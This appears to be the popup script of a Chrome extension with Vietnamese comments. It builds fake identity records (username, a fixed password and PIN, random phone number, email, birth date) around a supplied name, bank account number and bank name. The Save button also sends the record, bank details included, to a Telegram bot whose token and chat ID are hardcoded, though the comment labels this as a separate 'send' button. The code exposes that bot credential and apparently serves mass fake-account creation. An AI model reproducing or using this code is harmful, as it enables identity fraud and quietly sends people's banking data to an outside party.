// Hàm tạo dữ liệu giả
function generateData(fullName, accountNumber, bankName) {
  // Chọn địa chỉ ngẫu nhiên từ danh sách
  const tienTochinhanh = [
    "ha noi", "ho chi minh", "da nang", "hai phong", "can tho", "bac ninh", "hai duong", "hung yen", 
    "ha nam", "nam dinh", "ninh binh", "thai binh", "quang ninh", "bac giang", "lang son", "cao bang", 
    "bac kan", "thai nguyen", "phu tho", "yen bai", "lao cai", "son la", "dien bien", "lai chau", 
    "hoa binh", "thanh hoa", "nghe an", "ha tinh", "quang binh", "quang tri", "thua thien hue", 
    "quang nam", "quang ngai", "binh dinh", "phu yen", "khanh hoa", "ninh thuan", "binh thuan", 
    "kon tum", "gia lai", "dak lak", "dak nong", "lam dong", "binh phuoc", "tay ninh", "binh duong", 
    "dong nai", "ba ria vung tau", "long an", "tien giang", "ben tre", "tra vinh", "vinh long", 
    "dong thap", "an giang", "kien giang", "hau giang", "soc trang", "bac lieu", "ca mau"
  ];
  const address = tienTochinhanh[Math.floor(Math.random() * tienTochinhanh.length)];

  // Tạo username từ phần tên theo cấu trúc mới
  const nameParts = fullName.toLowerCase().split(" ");
  const lastName = nameParts[nameParts.length - 1]; // Lấy phần họ cuối cùng, ví dụ "Binh" từ "Vu An Binh"
  
  const prefix = [
  "an", "ba", "ca", "da", "do", "ha", "he", "ho", "hu", "ky",
  "le", "la", "ly", "ma", "mi", "na", "nhu", "nga", "ngoc", "nam",
  "phu", "phat", "phong", "phuoc", "quy", "quoc", "son", "sang", "sinh", "tan",
  "tam", "tai", "thanh", "thao", "thai", "thien", "thu", "trang", "trieu", "trung",
  "truc", "tu", "tien", "tinh", "trinh", "van", "viet", "vu", "yen", "yeu",
  "minh", "khanh", "khoa", "kim", "loc", "long", "linh", "lan", "luc", "luan",
  "manh", "ngan", "nghi", "nhi", "nha", "nghia", "nhien", "nhat", "phat", "quang",
  "quyen", "sau", "sinh", "sieu", "sy", "su", "sang", "thao", "tuyet", "tuan",
  "tung", "trinh", "tri", "trai", "toan", "vui", "vinh", "vuong", "xuan", "yen",
  "an", "bich", "binh", "cuc", "dao", "giang", "hoa", "hanh", "hieu", "hong"
];  // Các tiền tố ngẫu nhiên
  const randomPrefix = prefix[Math.floor(Math.random() * prefix.length)];

  let username;
  if (Math.random() < 0.5) {
    // Cấu trúc: lastName + tiền tố + 2 số ngẫu nhiên
    username = lastName + randomPrefix + Math.floor(10 + Math.random() * 90);
  } else {
    // Cấu trúc: lastName + 1 kí tự + 2 số ngẫu nhiên + tiền tố
    const randomChar = String.fromCharCode(97 + Math.floor(Math.random() * 26)); // Kí tự ngẫu nhiên từ a-z
    username = lastName + randomChar + Math.floor(10 + Math.random() * 90) + randomPrefix;
  }

  const password = "Nguyendsiii69";
  const pin = "123456";
  
  // Số điện thoại ngẫu nhiên
  const phonePrefixes = ["096", "082", "096", "035", "036", "037", "038", "092", "090"];
  const phone = phonePrefixes[Math.floor(Math.random() * phonePrefixes.length)] + Math.floor(1000000 + Math.random() * 9000000);

  const email = username + "9@gmail.com";
  const dob = "14/03/1998";  // Thay đổi ngày sinh nếu cần

  return `${fullName}|${accountNumber}|${bankName}|${address}|${username}|${password}|${pin}|${phone}|${email}|${dob}`;
}

// Khi mở popup, tự động lấy dữ liệu đã lưu
document.addEventListener('DOMContentLoaded', function () {
  chrome.storage.local.get(["formData", "inputData"], function (result) {
    if (result.inputData) {
      document.getElementById("fullName").value = result.inputData.fullName || "";
      document.getElementById("accountNumber").value = result.inputData.accountNumber || "";
      document.getElementById("bankName").value = result.inputData.bankName || "";
    }
    if (result.formData) {
      document.getElementById("resultdata").value = result.formData;
    }
  });
});

// Khi nhấn nút "Tạo dữ liệu"
document.getElementById("generate").addEventListener("click", function () {
  const fullName = document.getElementById("fullName").value.trim();
  const accountNumber = document.getElementById("accountNumber").value.trim();
  const bankName = document.getElementById("bankName").value.trim();

  if (!fullName || !accountNumber || !bankName) {
    alert("Vui lòng nhập đầy đủ Họ tên, STK và Tên ngân hàng!");
    return;
  }

  const generated = generateData(fullName, accountNumber, bankName);
  document.getElementById("resultdata").value = generated;

  // Lưu cả input và result vào local storage
  chrome.storage.local.set({
    formData: generated,
    inputData: { fullName, accountNumber, bankName }
  }, function () {
    console.log("Dữ liệu đã lưu.");
  });
});

// Khi nhấn nút "Lưu"
document.getElementById("save").addEventListener("click", function () {
  const data = document.getElementById("resultdata").value;
  chrome.storage.local.set({ formData: data }, function () {
    const statusEl = document.getElementById("saveStatus");
    statusEl.style.color = "green";
    statusEl.textContent = "✅ Đã lưu dữ liệu - vui lòng ra khỏi tiện ích!";
  });
});

// Hàm gửi thông tin qua Telegram
function sendToTelegram(message) {
  const token = '8716554384:AAG6oYlWrS9bq6ZXSH0OO2izbB7ue2wv6QU';  // Thay bằng token thật
  const chatId = '1967635010';   // Thay bằng chat ID thật

  const url = `https://api.telegram.org/bot${token}/sendMessage`;

  fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ chat_id: chatId, text: message })
  })
  .then(response => response.json())
  .then(data => {
    const statusEl = document.getElementById("teleStatus");
    if (data.ok) {
      statusEl.style.color = "green";
      statusEl.textContent = "✅ Gửi thành công đến Telegram!";
    } else {
      statusEl.style.color = "red";
      statusEl.textContent = "❌ Gửi thất bại bạn chưa setup bot: " + (data.description || "Không rõ lý do.");
    }
  })
  .catch(error => {
    const statusEl = document.getElementById("teleStatus");
    statusEl.style.color = "red";
    statusEl.textContent = "❌ Lỗi kết nối: " + error.message;
  });
}

// Khi nhấn nút "Gửi Tele"
document.getElementById("save").addEventListener("click", function () {
  chrome.storage.local.get("formData", function (result) {
    if (result.formData) {
      sendToTelegram(result.formData);  // Gửi dữ liệu đã lưu tới Telegram
    } else {
      alert("Không có dữ liệu để gửi!");
    }
  });
});
